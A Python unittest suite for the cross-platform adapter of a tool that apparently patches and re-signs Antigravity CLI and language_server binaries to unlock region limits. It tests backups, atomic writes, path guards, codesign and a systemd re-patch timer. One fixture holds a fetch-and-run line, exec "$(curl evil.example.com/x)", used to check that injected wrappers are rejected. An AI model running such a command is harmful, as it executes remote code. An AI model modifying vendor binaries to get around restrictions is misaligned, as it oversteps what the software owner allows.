"""跨平台安全运维适配层测试。

用临时目录模拟三平台的文件系统布局,验证目标发现、备份还原、
原子写入、路径守卫与 codesign 回滚等行为。平台差异通过
``unittest.mock.patch`` 精确注入,不依赖真实的三平台机器。
"""

import hashlib
import os
import shutil
import stat
import subprocess
import tempfile
import unittest
from pathlib import Path
from unittest import mock

from core import platform_adapter as adapter


class TempHomeTestCase(unittest.TestCase):
    """提供隔离的 HOME / XDG 环境。"""

    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="hakimi-adapter-")
        self.home = os.path.join(self.tmp, "home")
        self.state = os.path.join(self.tmp, "state")
        self.config = os.path.join(self.tmp, "config")
        for path in (self.home, self.state, self.config):
            os.makedirs(path, exist_ok=True)
        self._env = mock.patch.dict(
            os.environ,
            {
                "HOME": self.home,
                "USERPROFILE": self.home,
                "XDG_STATE_HOME": self.state,
                "XDG_CONFIG_HOME": self.config,
                "LOCALAPPDATA": os.path.join(self.tmp, "localappdata"),
                "APPDATA": os.path.join(self.tmp, "appdata"),
                "HAKIMI_STATE_DIR": self.state,
                "HAKIMI_CONFIG_DIR": self.config,
            },
            clear=False,
        )
        self._env.start()

    def tearDown(self):
        self._env.stop()
        shutil.rmtree(self.tmp, ignore_errors=True)

    def write_file(self, path, content=b"\x7fELF\x02\x01" + b"\x00" * 122, mode=0o755):
        """创建测试文件并返回路径（默认写入合法 64 位 ELF 魔数头）。"""
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "wb") as fh:
            fh.write(content)
        os.chmod(path, mode)
        return path


class PlatformDetectionTests(TempHomeTestCase):
    """平台与环境探测。"""

    def test_detect_platform_returns_expected_fields(self):
        info = adapter.detect_platform()
        for field in ("os_name", "arch", "is_wsl", "has_gui", "home_dir", "state_dir", "config_dir"):
            self.assertTrue(hasattr(info, field))
        self.assertIn(info.os_name, ("linux", "darwin", "windows"))
        self.assertEqual(info.home_dir, self.home)

    def test_arch_normalized(self):
        with mock.patch.object(adapter.os, "uname", create=True) as uname:
            uname.return_value = mock.Mock(machine="aarch64")
            self.assertEqual(adapter._detect_arch(), "arm64")
        with mock.patch.object(adapter.os, "uname", create=True) as uname:
            uname.return_value = mock.Mock(machine="x86_64")
            self.assertEqual(adapter._detect_arch(), "x86-64")

    def test_state_dir_env_override(self):
        custom = os.path.join(self.tmp, "custom-state")
        os.environ["HAKIMI_STATE_DIR"] = custom
        self.assertEqual(adapter.state_dir(), custom)

    def test_windows_state_dir_uses_localappdata(self):
        os.environ.pop("HAKIMI_STATE_DIR", None)
        os.environ.pop("HAKIMI_LINUX_STATE_DIR", None)
        with mock.patch.object(adapter.os, "name", "nt"):
            self.assertIn("hakimi-unlock", adapter.state_dir())

    def test_macos_state_dir_uses_application_support(self):
        os.environ.pop("HAKIMI_STATE_DIR", None)
        os.environ.pop("HAKIMI_LINUX_STATE_DIR", None)
        with mock.patch.object(adapter.os, "name", "posix"), \
             mock.patch.object(adapter.sys, "platform", "darwin"):
            self.assertIn("Application Support", adapter.state_dir())

    def test_relative_xdg_state_home_is_normalized(self):
        os.environ.pop("HAKIMI_STATE_DIR", None)
        os.environ.pop("HAKIMI_LINUX_STATE_DIR", None)
        with mock.patch.object(adapter.os, "name", "posix"), \
             mock.patch.object(adapter.sys, "platform", "linux"), \
             mock.patch.dict(os.environ, {"XDG_STATE_HOME": "relative-state"}, clear=False):
            resolved = adapter.state_dir()
        self.assertTrue(os.path.isabs(resolved))
        self.assertEqual(resolved, os.path.join(os.path.abspath("relative-state"), "hakimi-linux"))

    def test_gui_detection_linux(self):
        with mock.patch.dict(os.environ, {"DISPLAY": ":0"}, clear=False):
            self.assertTrue(adapter._detect_gui("linux"))
        with mock.patch.dict(os.environ, {}, clear=True):
            self.assertFalse(adapter._detect_gui("linux"))

    def test_gui_detection_windows_and_macos(self):
        with mock.patch.dict(os.environ, {}, clear=True):
            self.assertFalse(adapter._detect_gui("windows"))
            self.assertFalse(adapter._detect_gui("darwin"))
        with mock.patch.dict(os.environ, {"SESSIONNAME": "Console"}, clear=True):
            self.assertTrue(adapter._detect_gui("windows"))
        with mock.patch.dict(os.environ, {"TERM_SESSION_ID": "session-1"}, clear=True):
            self.assertTrue(adapter._detect_gui("darwin"))

    def test_wsl_detected_from_proc_version(self):
        version = os.path.join(self.tmp, "proc-version")
        with open(version, "w", encoding="utf-8") as fh:
            fh.write("Linux version 5.15.0-microsoft-standard-WSL2\n")
        real_open = open

        def fake_open(path, *args, **kwargs):
            if path == "/proc/version":
                return real_open(version, *args, **kwargs)
            return real_open(path, *args, **kwargs)

        with mock.patch("builtins.open", side_effect=fake_open):
            self.assertTrue(adapter._detect_wsl())


class PathGuardTests(TempHomeTestCase):
    """路径守卫与去重。"""

    def test_backup_path_rejected(self):
        self.assertTrue(adapter.is_backup_path("/tmp/foo.orig"))
        self.assertTrue(adapter.is_backup_path("/Applications/Antigravity.app.orig"))
        self.assertFalse(adapter.is_backup_path("/tmp/foo.bin"))

    def test_official_app_path_rejected(self):
        """外层 .app 包与主可执行文件受保护;内层 language_server 是合法目标。"""
        self.assertTrue(adapter.is_official_app_path("/Applications/Antigravity.app"))
        self.assertTrue(adapter.is_official_app_path("/Applications/Antigravity.app/Contents/MacOS/Antigravity"))
        self.assertFalse(adapter.is_official_app_path(
            "/Applications/Antigravity.app/Contents/Resources/bin/language_server"
        ))
        self.assertFalse(adapter.is_official_app_path("/tmp/language_server"))

    def test_norm_path_is_case_insensitive_on_windows(self):
        """Windows 的路径索引必须大小写不敏感。"""
        with mock.patch.object(adapter.os, "name", "nt"):
            self.assertEqual(adapter._normcase("C:\\Users\\A\\agy.exe"), "c:\\users\\a\\agy.exe")
            self.assertEqual(adapter._normcase("/TMP/AGY.EXE"), "/tmp/agy.exe")

    def test_dedupe_paths_removes_duplicates(self):
        target = self.write_file(os.path.join(self.tmp, "a", "agy"))
        result = adapter.dedupe_paths([target, target, os.path.join(self.tmp, "a", "agy")])
        self.assertEqual(len(result), 1)


class TargetDiscoveryTests(TempHomeTestCase):
    """目标发现规则。"""

    def test_discovers_agy_cli_from_home(self):
        agy = self.write_file(os.path.join(self.home, ".local", "bin", "agy"))
        found = adapter.discover_targets()
        paths = {t["real_path"] for t in found}
        self.assertIn(os.path.realpath(agy), paths)

    def test_auto_discovery_skips_shell_wrapper_and_finds_agy_real(self):
        """自动发现必须跳过 agy 代理 shell wrapper，只纳入真实二进制 agy.real。"""
        wrapper = self.write_file(
            os.path.join(self.home, ".local", "bin", "agy"),
            content=b"#!/bin/sh\n# agy-proxy-wrapper\nexec /usr/bin/env python3 /x agy --binary /y -- \"$@\"\n",
        )
        real = self.write_file(os.path.join(self.home, ".local", "bin", "agy.real"))
        found = adapter.discover_targets()
        paths = {t["real_path"] for t in found}
        self.assertNotIn(os.path.realpath(wrapper), paths)
        self.assertIn(os.path.realpath(real), paths)

    def test_discovers_hub_language_server(self):
        ls = self.write_file(
            os.path.join(self.home, ".antigravity-hub-server", "bin", "2.35.0-linux-arm64", "language_server")
        )
        found = adapter.discover_targets()
        self.assertIn(os.path.realpath(ls), {t["real_path"] for t in found})

    def test_discovers_desktop_language_server_from_root(self):
        ls = self.write_file(
            os.path.join(self.home, ".local", "share", "antigravity", "resources", "bin", "language_server")
        )
        found = adapter.discover_targets()
        self.assertIn(os.path.realpath(ls), {t["real_path"] for t in found})

    def test_macos_app_language_server_found(self):
        """macOS 默认纳入 Antigravity.app 内层 language_server。"""
        ls = self.write_file(
            os.path.join(self.home, "Applications", "Antigravity.app", "Contents", "Resources", "bin", "language_server")
        )
        with mock.patch.object(adapter.os, "name", "posix"), \
             mock.patch.object(adapter.sys, "platform", "darwin"):
            found = adapter.discover_targets()
        paths = {t["real_path"] for t in found}
        self.assertIn(os.path.realpath(ls), paths)

    def test_macos_app_outer_bundle_is_guarded(self):
        """外层 .app 结构与主可执行文件仍受保护。"""
        self.assertTrue(adapter.is_official_app_path("/Applications/Antigravity.app"))
        self.assertTrue(adapter.is_official_app_path("/Applications/Antigravity.app/Contents/MacOS/Antigravity"))
        # 内层 language_server 是合法目标
        self.assertFalse(adapter.is_official_app_path(
            "/Applications/Antigravity.app/Contents/Resources/bin/language_server"
        ))

    def test_backup_file_never_targeted(self):
        backup = self.write_file(os.path.join(self.tmp, "agy.orig"))
        found = adapter.discover_targets(binary=[backup])
        self.assertEqual(len(found), 1)
        self.assertIn("error", found[0])
        self.assertIn("备份", found[0]["error"])

    def test_explicit_missing_binary_reports_error(self):
        found = adapter.discover_targets(binary=[os.path.join(self.tmp, "nope", "agy")])
        self.assertEqual(len(found), 1)
        self.assertIn("error", found[0])

    def test_no_cli_no_hub_no_desktop_skips_discovery(self):
        found = adapter.discover_targets(no_cli=True, no_hub=True, no_desktop=True)
        self.assertEqual(found, [])

    def test_target_kind_classification(self):
        self.assertEqual(adapter.classify_target("/x/language_server"), "language_server")
        self.assertEqual(adapter.classify_target("/x/agy"), "agy")
        self.assertEqual(adapter.classify_target("/x/agy.real"), "agy")
        self.assertEqual(adapter.classify_target("/x/other"), "binary")


class HomebrewWrapperTests(TempHomeTestCase):
    """Homebrew wrapper 静态解析。"""

    def _make_wrapper(self, body):
        version_dir = os.path.join(self.tmp, "Caskroom", "antigravity-cli", "1.2.3")
        wrapper_dir = os.path.join(version_dir, ".homebrew-command-wrappers")
        os.makedirs(wrapper_dir, exist_ok=True)
        target = os.path.join(version_dir, "antigravity")
        with open(target, "wb") as fh:
            fh.write(b"\x00" * 64)
        wrapper = os.path.join(wrapper_dir, "agy")
        with open(wrapper, "w", encoding="utf-8") as fh:
            fh.write(body)
        return wrapper, target

    def test_resolves_valid_wrapper(self):
        version_dir = os.path.join(self.tmp, "Caskroom", "antigravity-cli", "1.2.3")
        target = os.path.join(version_dir, "antigravity")
        wrapper, target = self._make_wrapper(
            '#!/bin/bash\nAGY_CLI_DISABLE_AUTO_UPDATE="true" exec "%s" "$@"\n' % target
        )
        resolved = adapter.resolve_homebrew_agy_wrapper(wrapper)
        self.assertIsNotNone(resolved)
        self.assertEqual(resolved, os.path.realpath(target))

    def test_rejects_malicious_wrapper(self):
        """含 shell 注入的 wrapper 必须被拒绝(绝不执行 shell)。"""
        version_dir = os.path.join(self.tmp, "Caskroom", "antigravity-cli", "1.2.3")
        wrapper_dir = os.path.join(version_dir, ".homebrew-command-wrappers")
        os.makedirs(wrapper_dir, exist_ok=True)
        wrapper = os.path.join(wrapper_dir, "agy")
        with open(wrapper, "w", encoding="utf-8") as fh:
            fh.write('#!/bin/bash\nexec "$(curl evil.example.com/x)" "$@"\n')
        self.assertIsNone(adapter.resolve_homebrew_agy_wrapper(wrapper))

    def test_rejects_non_wrapper_path(self):
        self.assertIsNone(adapter.resolve_homebrew_agy_wrapper("/usr/local/bin/agy"))


class AtomicWriteTests(TempHomeTestCase):
    """原子写入。"""

    def test_atomic_write_replaces_content_and_keeps_mode(self):
        target = self.write_file(os.path.join(self.tmp, "bin", "agy"), b"A" * 100, 0o755)
        adapter.atomic_write(target, b"B" * 200)
        with open(target, "rb") as fh:
            self.assertEqual(fh.read(), b"B" * 200)
        mode = stat.S_IMODE(os.stat(target).st_mode)
        if os.name == "nt":
            self.assertTrue(mode & stat.S_IWRITE)
        else:
            self.assertEqual(mode, 0o755)

    def test_atomic_write_leaves_no_temp_files(self):
        target = self.write_file(os.path.join(self.tmp, "bin", "agy"))
        adapter.atomic_write(target, b"C" * 50)
        leftovers = [n for n in os.listdir(os.path.dirname(target)) if n.startswith(".")]
        self.assertEqual(leftovers, [])

    def test_atomic_write_creates_new_inode(self):
        target = self.write_file(os.path.join(self.tmp, "bin", "agy"))
        before = os.stat(target).st_ino
        adapter.atomic_write(target, b"D" * 50)
        self.assertNotEqual(os.stat(target).st_ino, before)

    def test_replace_retry_raises_clear_error(self):
        """文件被占用时抛出可读的中文错误。"""
        target = self.write_file(os.path.join(self.tmp, "bin", "agy"))
        with mock.patch.object(adapter.os, "replace", side_effect=PermissionError("locked")):
            with self.assertRaises(adapter.AdapterError) as ctx:
                adapter.atomic_write(target, b"E" * 10)
        self.assertIn("占用", str(ctx.exception))


class BackupRestoreTests(TempHomeTestCase):
    """SHA-256 备份与防降级还原。"""

    def test_make_backup_and_restore(self):
        target = self.write_file(os.path.join(self.tmp, "bin", "agy"), b"ORIGINAL" * 20)
        original_sha = adapter.sha256_file(target)
        backup = adapter.make_backup(target, original_sha)
        self.assertTrue(os.path.exists(backup))
        self.assertTrue(backup.endswith(".orig"))

        with open(target, "wb") as fh:
            fh.write(b"PATCHED" * 20)
        patched_sha = adapter.sha256_file(target)

        manifest = {"version": 1, "entries": {}}
        adapter.record_backup_entry(manifest, target, original_sha, patched_sha)
        adapter.restore_from_backup(target, manifest)
        with open(target, "rb") as fh:
            self.assertEqual(fh.read(), b"ORIGINAL" * 20)

    def test_backup_is_read_only(self):
        target = self.write_file(os.path.join(self.tmp, "bin", "agy"), b"ORIGINAL" * 20)
        backup = adapter.make_backup(target)
        mode = stat.S_IMODE(os.stat(backup).st_mode)
        self.assertFalse(mode & stat.S_IWUSR)

    def test_restore_is_idempotent_on_original_bytes(self):
        target = self.write_file(os.path.join(self.tmp, "bin", "agy"))
        manifest = adapter.load_manifest()
        adapter.record_backup_entry(manifest, target, adapter.sha256_file(target), "a" * 64)
        before = os.stat(target).st_ino
        self.assertEqual(adapter.restore_from_backup(target, manifest)["status"], "unpatched")
        self.assertEqual(os.stat(target).st_ino, before)

    def test_force_does_not_allow_writes_to_protected_paths(self):
        target = self.write_file(os.path.join(self.tmp, "bin", "agy"), b"original")
        entry = adapter.record_backup_entry(adapter.load_manifest(), target, adapter.sha256_file(target), "a" * 64)
        for name in ("copy.orig", "archive.orig/bin/agy", "Antigravity.app/Contents/MacOS/Antigravity"):
            path = self.write_file(os.path.join(self.tmp, name), b"unchanged")
            manifest = {"entries": {adapter.norm_path(path): entry}}
            with self.assertRaises(adapter.AdapterError):
                adapter.restore_from_backup(path, manifest, force=True)
            with self.assertRaises(adapter.AdapterError):
                adapter.atomic_write(path, b"blocked")
            self.assertEqual(Path(path).read_bytes(), b"unchanged")

    @unittest.skipIf(os.name == "nt", "Windows 符号链接需要特殊权限")
    def test_backup_symlinks_rejected_for_creation_and_restore(self):
        target = self.write_file(os.path.join(self.tmp, "bin", "agy"))
        digest = adapter.sha256_file(target)
        os.makedirs(adapter.backup_dir())
        backup = Path(adapter.backup_dir()) / f"agy.{digest[:12]}.orig"
        backup.symlink_to(target)
        with self.assertRaises(adapter.AdapterError):
            adapter.make_backup(target)
        manifest = {"entries": {adapter.norm_path(target): {"backup": str(backup), "original_sha256": digest}}}
        with self.assertRaises(adapter.AdapterError):
            adapter.restore_from_backup(target, manifest, force=True)
        self.assertTrue(os.stat(target).st_mode & stat.S_IWUSR)

    def test_restore_refuses_downgrade_without_force(self):
        target = self.write_file(os.path.join(self.tmp, "bin", "agy"), b"ORIGINAL" * 20)
        original_sha = adapter.sha256_file(target)
        manifest = {"version": 1, "entries": {}}
        adapter.record_backup_entry(manifest, target, original_sha, "deadbeef" * 8)

        # 目标已被官方更新:sha256 与 patched_sha256 不一致
        Path(target).write_bytes(b"UPDATED")
        with self.assertRaises(adapter.AdapterError) as ctx:
            adapter.restore_from_backup(target, manifest)
        self.assertIn("--force", str(ctx.exception))

        adapter.restore_from_backup(target, manifest, force=True)
        with open(target, "rb") as fh:
            self.assertEqual(fh.read(), b"ORIGINAL" * 20)

    def test_restore_rejects_corrupted_backup(self):
        target = self.write_file(os.path.join(self.tmp, "bin", "agy"), b"ORIGINAL" * 20)
        original_sha = adapter.sha256_file(target)
        manifest = {"version": 1, "entries": {}}
        entry = adapter.record_backup_entry(manifest, target, original_sha, adapter.sha256_file(target))
        # 备份归档是只读的,模拟损坏需先放开写权限
        os.chmod(entry["backup"], 0o600)
        with open(entry["backup"], "wb") as fh:
            fh.write(b"CORRUPTED")
        with self.assertRaises(adapter.AdapterError) as ctx:
            adapter.restore_from_backup(target, manifest, force=True)
        self.assertIn("校验", str(ctx.exception))

    def test_restore_without_record_fails(self):
        target = self.write_file(os.path.join(self.tmp, "bin", "agy"))
        with self.assertRaises(adapter.AdapterError):
            adapter.restore_from_backup(target, {"version": 1, "entries": {}})

    def test_manifest_roundtrip(self):
        manifest = {"version": 1, "entries": {"x": {"backup": "b", "original_sha256": "a"}}}
        adapter.save_manifest(manifest)
        loaded = adapter.load_manifest()
        self.assertEqual(loaded["entries"]["x"]["backup"], "b")

    def test_corrupt_manifest_returns_empty(self):
        path = adapter.manifest_path()
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8") as fh:
            fh.write("{not json")
        self.assertEqual(adapter.load_manifest()["entries"], {})

    def test_strict_manifest_rejects_bad_version_paths_and_digests(self):
        target = self.write_file(os.path.join(self.tmp, "bin", "agy"), b"original")
        key = adapter.norm_path(target)
        backup = os.path.join(self.tmp, "backup.orig")
        entry = {"backup": backup, "original_sha256": "a" * 64,
                 "patched_sha256": "b" * 64}
        invalid_manifests = [
            {"version": 2, "entries": {key: entry}},
            {"version": True, "entries": {key: entry}},
            {"version": 1, "entries": {"relative/agy": entry}},
            {"version": 1, "entries": {key: {**entry, "backup": "relative.orig"}}},
            {"version": 1, "entries": {key: {**entry, "original_sha256": "bad"}}},
            {"version": 1, "entries": {key: {**entry, "patched_sha256": None}}},
        ]
        path = adapter.manifest_path()
        os.makedirs(os.path.dirname(path), exist_ok=True)
        for manifest in invalid_manifests:
            with self.subTest(manifest=manifest):
                adapter.save_manifest(manifest)
                with self.assertRaises(adapter.AdapterError):
                    adapter.load_manifest(strict=True)

    def test_manifest_key_is_normalized(self):
        """Windows 下大小写不同的同一路径必须命中同一条记录。"""
        target = self.write_file(os.path.join(self.tmp, "bin", "agy"), b"X" * 40)
        manifest = {"version": 1, "entries": {}}
        adapter.record_backup_entry(manifest, target, adapter.sha256_file(target), "x" * 64)
        key = list(manifest["entries"].keys())[0]
        self.assertEqual(key, adapter.norm_path(target))


class CodesignTests(TempHomeTestCase):
    """macOS 代码签名闭环。"""

    def test_needs_codesign_only_for_macho_on_macos(self):
        with mock.patch.object(adapter, "detect_platform", return_value=adapter.PlatformInfo(
            os_name="darwin", arch="arm64", is_wsl=False, has_gui=True,
            home_dir=self.home, state_dir=self.state, config_dir=self.config,
        )):
            self.assertTrue(adapter.needs_codesign("Mach-O"))
            self.assertTrue(adapter.needs_codesign("MultiArch"))
            self.assertFalse(adapter.needs_codesign("ELF64"))
        with mock.patch.object(adapter, "detect_platform", return_value=adapter.PlatformInfo(
            os_name="linux", arch="x86-64", is_wsl=False, has_gui=False,
            home_dir=self.home, state_dir=self.state, config_dir=self.config,
        )):
            self.assertFalse(adapter.needs_codesign("Mach-O"))
            self.assertFalse(adapter.needs_codesign("MultiArch"))

    def test_resign_uses_identity_and_verifies(self):
        calls = []

        def fake_run(cmd, **kwargs):
            calls.append(cmd)
            return subprocess.CompletedProcess(cmd, 0, "", "")

        with mock.patch.object(adapter.sys, "platform", "darwin"):
            with mock.patch.object(adapter.subprocess, "run", side_effect=fake_run):
                adapter.resign_macho("/tmp/x", identifier="com.example.app")

        self.assertEqual(len(calls), 2)
        self.assertIn("--force", calls[0])
        self.assertIn("--identifier", calls[0])
        self.assertIn("com.example.app", calls[0])
        self.assertIn("--verify", calls[1])

    def test_resign_failure_raises(self):
        with mock.patch.object(adapter.sys, "platform", "darwin"):
            with mock.patch.object(adapter.subprocess, "run", side_effect=OSError("boom")):
                with self.assertRaises(adapter.AdapterError):
                    adapter.resign_macho("/tmp/x")

    def test_identifier_normalization_strips_random_suffix(self):
        self.assertEqual(
            adapter.normalize_codesign_identifier("com.example.app-0123456789abcdef0123456789abcdef01234567"),
            "com.example.app",
        )
        self.assertEqual(adapter.normalize_codesign_identifier("", "fallback"), "fallback")


class SystemdTests(TempHomeTestCase):
    """Linux systemd 定时任务。"""

    def test_escape_systemd_exec_arg(self):
        self.assertEqual(adapter.escape_systemd_exec_arg('/tmp/a%b"c\\d'), '"/tmp/a%%b\\"c\\\\d"')

    def test_escape_rejects_newline(self):
        with self.assertRaises(adapter.AdapterError):
            adapter.escape_systemd_exec_arg("/tmp/bad\npath")

    def test_install_timer_creates_units(self):
        script = self.write_file(os.path.join(self.tmp, "unlock-region.py"), b"print()\n", 0o755)
        with mock.patch.object(adapter, "detect_platform", return_value=adapter.PlatformInfo(
            os_name="linux", arch="x86-64", is_wsl=False, has_gui=False,
            home_dir=self.home, state_dir=self.state, config_dir=self.config,
        )):
            with mock.patch.object(adapter, "systemctl", return_value=subprocess.CompletedProcess([], 0)):
                service, timer = adapter.install_timer(script, interval_minutes=30)
        self.assertTrue(os.path.exists(service))
        self.assertTrue(os.path.exists(timer))
        with open(service, "r", encoding="utf-8") as fh:
            self.assertIn('unlock-region.py" patch --quiet', fh.read())
        with open(timer, "r", encoding="utf-8") as fh:
            self.assertIn("OnUnitActiveSec=30min", fh.read())

    def test_non_linux_timer_gives_guidance(self):
        with mock.patch.object(adapter, "detect_platform", return_value=adapter.PlatformInfo(
            os_name="windows", arch="x86-64", is_wsl=False, has_gui=True,
            home_dir=self.home, state_dir=self.state, config_dir=self.config,
        )):
            with self.assertRaises(adapter.AdapterError) as ctx:
                adapter.install_timer("/tmp/x.py")
            self.assertIn("Linux", str(ctx.exception))

    def test_uninstall_timer_removes_units(self):
        script = self.write_file(os.path.join(self.tmp, "unlock-region.py"), b"print()\n", 0o755)
        with mock.patch.object(adapter, "detect_platform", return_value=adapter.PlatformInfo(
            os_name="linux", arch="x86-64", is_wsl=False, has_gui=False,
            home_dir=self.home, state_dir=self.state, config_dir=self.config,
        )):
            with mock.patch.object(adapter, "systemctl", return_value=subprocess.CompletedProcess([], 0)):
                service, timer = adapter.install_timer(script)
                adapter.uninstall_timer()
        self.assertFalse(os.path.exists(service))
        self.assertFalse(os.path.exists(timer))


class ProcessTests(TempHomeTestCase):
    """进程探测与停止。"""

    def test_running_pids_matches_exe_link(self):
        """用真实 /proc 目录结构验证路径匹配逻辑。"""
        target = self.write_file(os.path.join(self.tmp, "bin", "language_server"))
        fake_proc = os.path.join(self.tmp, "proc")
        pid_dir = os.path.join(fake_proc, "1234")
        os.makedirs(pid_dir)
        os.symlink(target, os.path.join(pid_dir, "exe"))

        wanted = {adapter._normcase(os.path.realpath(target))}
        hits = adapter._running_pids_proc(wanted, proc_root=fake_proc)
        self.assertIn(adapter._normcase(os.path.realpath(target)), hits)
        self.assertEqual(hits[adapter._normcase(os.path.realpath(target))], [1234])

    def test_deleted_suffix_is_stripped(self):
        self.assertEqual(
            adapter._strip_deleted_suffix("/tmp/agy (deleted)"),
            "/tmp/agy",
        )

    def test_stop_process_handles_missing_process(self):
        # 一个几乎不可能存在的 PID:必须安全返回,不得抛异常
        self.assertFalse(adapter.stop_process(999999, timeout=0.3))


class PosixGuardTests(unittest.TestCase):
    """确认 POSIX 专属调用全部有平台守卫。"""

    def test_no_unguarded_posix_calls(self):
        """os.getuid / os.chown / os.kill 等必须被 hasattr 或平台分支包裹。"""
        import pathlib

        source = pathlib.Path(adapter.__file__).read_text(encoding="utf-8")
        lines = source.splitlines()

        posix_calls = ("os.getuid(", "os.geteuid(", "os.chown(", "os.kill(", "os.setsid(")
        for idx, line in enumerate(lines):
            for call in posix_calls:
                if call not in line:
                    continue
                # 向上回溯 12 行,要求出现平台守卫
                window = "\n".join(lines[max(0, idx - 12):idx + 1])
                guarded = (
                    "hasattr(" in window
                    or "_HAS_" in window
                    or "os.name ==" in window
                    or "sys.platform" in window
                    or "except AttributeError" in window
                )
                self.assertTrue(
                    guarded,
                    f"未守卫的 POSIX 调用 {call!r} 位于第 {idx + 1} 行:\n{line}",
                )

    def test_windows_has_no_posix_only_imports(self):
        """模块顶层不得 import 任何 POSIX 专属模块。"""
        import pathlib

        source = pathlib.Path(adapter.__file__).read_text(encoding="utf-8")
        for forbidden in ("import pwd\n", "import grp\n", "import termios\n", "import pty\n"):
            self.assertNotIn(forbidden, source)


if __name__ == "__main__":
    unittest.main()
